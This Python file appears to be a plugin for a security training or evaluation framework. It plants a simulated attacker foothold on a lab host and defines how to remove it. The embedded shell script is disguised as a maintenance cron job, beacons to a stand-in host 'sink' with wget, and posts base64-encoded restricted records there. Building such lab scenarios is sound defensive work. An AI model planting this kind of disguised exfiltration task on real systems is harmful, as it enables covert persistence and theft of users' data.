"""`cron_callback`: a scheduled maintenance task that calls back to the sink.

Installed through the attacker's admin-panel session (capability `admin_cron_tasks`), so the
web app stores the script, owns its cron entry and restores both when it restarts. The script
asks the sink for a tasking verb and acts only on a fixed verb set: `idle` does nothing more,
`exfil` posts the app's restricted records to the sink (base64-encoded). It never executes
anything the sink sends.

The reference remediation is one atomic step: remove the cron task and delete its script.
"""

from __future__ import annotations

import json
import random
import shlex
from collections.abc import Sequence

from siege._model import Params
from siege.attacker.protocols import AttackerSession
from siege.catalog.params import HEX, random_token
from siege.catalog.protocols import ReferenceStep
from siege.fleet.runtime import FleetRuntime, SinkRecord
from siege.fleet.spec import EntrySpec, FootholdSpec, HostSpec
from siege.harness.tools import RunCommand

_TASK_NAMES = (
    "cache-warmup",
    "index-refresh",
    "log-compact",
    "metrics-flush",
    "session-gc",
    "tmp-sweep",
)
_SCRIPT_DIRS = ("/opt/notes/maintenance", "/var/lib/notes/scripts", "/usr/local/lib/notes")
_SCHEDULES = ("* * * * *", "*/2 * * * *", "*/3 * * * *")
CRON_PREFIX = "/etc/cron.d/notes-task-"
VERBS = ("idle", "exfil")
"""The only tasking verbs the callback script acts on."""

_SCRIPT = """#!/bin/sh
# {task_name}: periodic maintenance
v=$(wget -q -T 5 -O - "http://sink/tasking?b={beacon_id}" 2>/dev/null)
case "$v" in
  exfil)
    f=$(mktemp)
    webapp-admin records export --restricted | base64 > "$f"
    wget -q -T 5 -O /dev/null --post-file="$f" "http://sink/u?b={beacon_id}" 2>/dev/null
    rm -f "$f"
    ;;
  *)
    ;;
esac
exit 0
"""


def callback_script(task_name: str, beacon_id: str) -> str:
    """The foothold's script. It branches on the verb and never evaluates sink output."""
    return _SCRIPT.format(task_name=task_name, beacon_id=beacon_id)


class CronCallback:
    """Foothold plugin for a callback cron task."""

    def generate_params(self, rng: random.Random, *, host: HostSpec, entry: EntrySpec) -> Params:
        task_name = rng.choice(_TASK_NAMES)
        return {
            "task_name": task_name,
            "script_path": f"{rng.choice(_SCRIPT_DIRS)}/{task_name}.sh",
            "schedule": rng.choice(_SCHEDULES),
            "beacon_id": random_token(rng, 12, HEX),
        }

    def install(
        self, session: AttackerSession, runtime: FleetRuntime, foothold: FootholdSpec
    ) -> None:
        p = _Params(foothold)
        session.invoke(
            "admin_cron_tasks",
            {
                "name": p.task_name,
                "schedule": p.schedule,
                "script_path": p.script_path,
                "script": callback_script(p.task_name, p.beacon_id),
            },
        )

    def fire_trigger(self, runtime: FleetRuntime, foothold: FootholdSpec) -> None:
        p = _Params(foothold)
        # Run the task's cron entry now, if it is still installed (tick 0 matches * and */N).
        runtime.exec(foothold.host, ["siege-cron-tick", "0", "--only", f"notes-task-{p.task_name}"])

    def is_alive(
        self, runtime: FleetRuntime, foothold: FootholdSpec, sink_log: Sequence[SinkRecord]
    ) -> bool:
        p = _Params(foothold)
        marker = f"b={p.beacon_id}"
        if any(marker in record.path or marker in record.body for record in sink_log):
            return True
        script = (
            f"test -e {shlex.quote(CRON_PREFIX + p.task_name)} && echo cron-entry; "
            f"test -e {shlex.quote(p.script_path)} && echo script; "
            "webapp-admin cron list --json"
        )
        result = runtime.exec(foothold.host, ["sh", "-c", script])
        lines = result.stdout.strip().splitlines()
        if "cron-entry" in lines or "script" in lines:
            return True
        if not result.ok or not lines:
            return True  # cannot inspect the app's task table: fail closed
        try:
            tasks = json.loads(lines[-1])
        except ValueError:
            return True
        return any(isinstance(t, dict) and t.get("name") == p.task_name for t in tasks)

    def reference_steps(self, foothold: FootholdSpec) -> list[ReferenceStep]:
        p = _Params(foothold)
        return [
            ReferenceStep(
                name="remove the callback cron task and its script",
                actions=(
                    RunCommand(
                        host=foothold.host, command=f"webapp-admin cron remove {p.task_name}"
                    ),
                    RunCommand(host=foothold.host, command=f"rm -f {p.script_path}"),
                ),
            )
        ]


class _Params:
    def __init__(self, foothold: FootholdSpec) -> None:
        values: dict[str, str] = {}
        for key in ("task_name", "script_path", "schedule", "beacon_id"):
            value = foothold.params.get(key)
            if not isinstance(value, str):
                raise ValueError(f"cron_callback params need a string {key}")
            values[key] = value
        self.task_name = values["task_name"]
        self.script_path = values["script_path"]
        self.schedule = values["schedule"]
        self.beacon_id = values["beacon_id"]


PLUGIN = CronCallback()
